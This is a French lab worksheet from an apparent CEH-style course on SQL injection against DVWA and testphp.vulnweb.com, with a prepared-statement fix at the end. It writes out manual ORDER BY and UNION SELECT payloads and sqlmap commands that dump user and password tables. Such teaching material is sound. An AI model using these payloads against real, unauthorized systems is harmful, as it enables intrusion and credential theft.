# Jour 15 : SQL Injection

**Durée** : 2h30 · **Niveau** : Intermédiaire · **Module CEH 15**

## Objectifs
- Appliquer le Module 15 (`15. SQL Injection.pdf`) et les techniques manuelles vues dans `manual sql injection tutorial.txt` et `sqlmap tutorial.txt`.
- Exploiter une injection SQL manuelle (détection, `ORDER BY`, `UNION SELECT`) puis automatisée avec sqlmap.
- Corriger avec des requêtes préparées.

## Environnement
Kali + **DVWA** (Metasploitable `http://<IP>/dvwa`), niveau *Low*. Les techniques des fichiers du dépôt visaient à l'origine un vrai site tiers (`burobd.org`) sans autorisation : on reproduit exactement la même méthode, mais uniquement sur DVWA/`testphp.vulnweb.com` (cible légale d'OWASP).

## Étapes
1. **Détection** : dans *SQL Injection*, saisis `1`, puis `1'` (erreur ?), puis `1' OR '1'='1`.
2. **Nombre de colonnes** (méthode `manual sql injection tutorial.txt`, adaptée en paramètre DVWA) :
   ```
   1' order by 1-- -
   1' order by 2-- -
   1' order by 3-- -   (erreur : 2 colonnes)
   ```
3. **UNION SELECT** :
   ```
   1' union select user(), database()-- -
   1' union select table_name, NULL from information_schema.tables where table_schema=database()-- -
   1' union select user, password from users-- -
   ```
4. Même méthode sur `http://testphp.vulnweb.com/listproducts.php?cat=1` (cible légale) : adapte le nombre de colonnes.
5. **Automatisation avec sqlmap** (reprends la syntaxe de `sqlmap tutorial.txt`, cible légale) :
   ```bash
   sqlmap -u "http://<IP>/dvwa/vulnerabilities/sqli/?id=1&Submit=Submit" \
     --cookie="PHPSESSID=<ton_id>; security=low" --batch --dbs
   sqlmap ... -D dvwa --tables
   sqlmap ... -D dvwa -T users -C user,password --dump
   ```
6. **Correction** : lis le code source du niveau *Impossible* (requête préparée `PDO::prepare`) et réécris l'équivalent.

## Questions
1. Pourquoi les requêtes préparées bloquent-elles l'injection alors que l'échappement manuel est fragile ?
2. Dans `manual sql injection tutorial.txt`, à quoi sert l'étape `order by` avant d'utiliser `UNION SELECT` ?
3. Pourquoi lancer ces mêmes commandes sur un site réel non autorisé (comme dans le fichier d'origine) constitue-t-il une infraction, même sans intention de nuire ?

## Livrable (rapport)
- Captures : détection, `UNION SELECT` affichant `user()`/`database()`, extraction de la table `users`.
- Résultat sqlmap (commande et extrait de sortie), cible légale uniquement.
- Version corrigée du code (requête préparée), commentée.
- Réponses aux 3 questions.
- **Bilan modules 11-15 (CEH)** : 5 lignes sur le passage de l'exploitation réseau à l'exploitation applicative.
